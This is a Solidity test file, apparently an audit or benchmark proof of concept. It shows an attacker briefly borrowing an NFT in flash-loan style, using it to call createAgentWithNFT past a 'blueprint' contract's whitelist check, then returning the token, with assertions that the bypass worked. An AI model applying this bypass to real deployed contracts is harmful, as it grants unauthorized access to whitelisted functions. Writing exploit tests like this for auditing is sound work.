// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract FlashNFT_278_L11_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 tokenId) external {
        ownerOf[tokenId] = to;
    }

    function transferFrom(address from, address to, uint256 tokenId) external {
        require(ownerOf[tokenId] == from, "not owner");
        ownerOf[tokenId] = to;
    }
}

contract Exploit_278_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("admin_action", 1);

        FlashNFT_278_L11_r1 nft = new FlashNFT_278_L11_r1();
        blueprint.setNFTContractAddress(address(nft));

        address lender = address(0xCAFE);
        address attacker = address(0xBEEF);
        _attacker(attacker);

        uint256 tokenId = 1;
        nft.mint(lender, tokenId);

        // Flash-loan style temporary ownership: lender -> attacker
        nft.transferFrom(lender, attacker, tokenId);

        bytes32 pid = keccak256("whitelist-bypass-flash-nft");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://example.com";

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            proposal,
            address(0),
            serverURL,
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Return the NFT after the transient ownership window
        nft.transferFrom(attacker, lender, tokenId);
        assertEq(nft.ownerOf(tokenId), lender, "NFT not returned");

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "agent was not created without whitelist"
        );
    }
}
